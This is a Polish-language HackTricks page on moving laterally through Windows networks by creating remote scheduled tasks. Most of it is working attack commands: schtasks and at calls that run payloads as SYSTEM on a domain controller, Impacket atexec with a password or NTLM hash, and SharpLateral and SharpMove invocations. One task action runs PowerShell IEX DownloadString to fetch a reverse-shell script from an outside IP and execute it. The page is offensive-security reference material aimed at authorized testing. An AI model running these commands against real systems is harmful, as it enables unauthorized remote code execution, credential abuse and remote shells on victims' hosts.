# AtExec / SchtasksExec

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-it-works"></span>Jak to działa

Mając dostęp administracyjny do hosta Windows, operator może zdalnie utworzyć i uruchomić zaplanowane zadanie. Opcja `/S` wybiera host zdalny, `/U` i `/P` podają poświadczenia potrzebne do utworzenia zadania, a `/RU` wybiera konto, na którym zadanie jest uruchamiane. Polecenie wskazane przez `/TR` musi istnieć w systemie zdalnym.<sup>[[1]](#references)</sup>

Starsze polecenie `at` również może zaplanować polecenie na hoście zdalnym, jeśli działa usługa Harmonogram zadań. Zaplanowane zadania są wykonywane na koncie usługi, którym często jest `SYSTEM`:<sup>[[5]](#references)</sup>

```cmd
at \\victim 23:00 shutdown -r
```

Utwórz zadanie, a następnie je uruchom:

```bash
schtasks /create /S <VICTIM> /TN <TASK_NAME> /TR C:\path\executable.exe /SC ONCE /ST 23:00 /RU SYSTEM
schtasks /run /S <VICTIM> /TN <TASK_NAME>
```

Na przykład:

```bash
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

W przypadku cyklicznego zadania cotygodniowego użyj prawidłowego harmonogramu tygodniowego i jawnie określ dzień:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC WEEKLY /D MON /ST 23:00 /RU SYSTEM /TN MyWeeklyTask /TR C:\Windows\Temp\payload.exe
schtasks /run /S dcorp-dc.domain.local /TN MyWeeklyTask
```

Akcja zadania może również bezpośrednio uruchomić PowerShell. Poniższy przykład laboratoryjny pobiera i uruchamia skrypt; payload należy hostować wyłącznie w infrastrukturze zatwierdzonej na potrzeby oceny:

```cmd
schtasks /create /S dcorp-dc.domain.local /SC ONCE /ST 23:00 /RU SYSTEM /TN MyNewTask /TR "powershell.exe -NoProfile -Command \"IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/InvokePowerShellTcp.ps1')\""
schtasks /run /S dcorp-dc.domain.local /TN MyNewTask
```

Impacket `atexec.py` automatyzuje zdalne wykonywanie poleceń za pośrednictwem usługi Harmonogram zadań i obsługuje uwierzytelnianie za pomocą hasła, skrótu NTLM lub Kerberos.<sup>[[2]](#references)</sup>

```bash
atexec.py 'DOMAIN'/'USER':'PASSWORD'@'target_ip' whoami
```

### <span class="translation-source-anchor" id="impacket-atexec-via-smb"></span>Impacket `atexec` przez SMB

Wykonuj polecenia za pomocą Harmonogramu zadań (używając _\pipe\atsvc_ przez SMB).\
W **kali** znajduje się w /usr/share/doc/python3-impacket/examples/

```bash
./atexec.py [[domain/]username[:password]@]<targetName or address> "command"
./atexec.py -hashes <LM:NT> administrator@10.10.10.175 "whoami"
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral i SharpMove

SharpLateral udostępnia metodę wykonywania zadań zaplanowanych:<sup>[[3]](#references)</sup>

```bash
SharpLateral schedule HOSTNAME C:\Users\Administrator\Desktop\malware.exe TaskName
```

SharpMove udostępnia inną implementację Harmonogramu zadań:<sup>[[4]](#references)</sup>

```bash
SharpMove.exe action=taskscheduler computername=remote.host.local command="C:\windows\temp\payload.exe" taskname=Debug amsi=true username=domain\\user password=password
```

Więcej informacji o [**używaniu schtasks z biletami silver — tutaj**](../active-directory-methodology/silver-ticket.md#host).

Po użyciu usuń zadania testowe:

```bash
schtasks /delete /S <VICTIM> /TN <TASK_NAME> /F
```

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Microsoft Learn — tworzenie zadań schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create)
- [2] [Fortra Impacket — atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [3] [SharpLateral](https://github.com/mertdas/SharpLateral)
- [4] [SharpMove](https://github.com/0xthirteen/SharpMove)
- [5] [Microsoft Learn — polecenie `at`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/at)

{{#include ../../banners/hacktricks-training.md}}
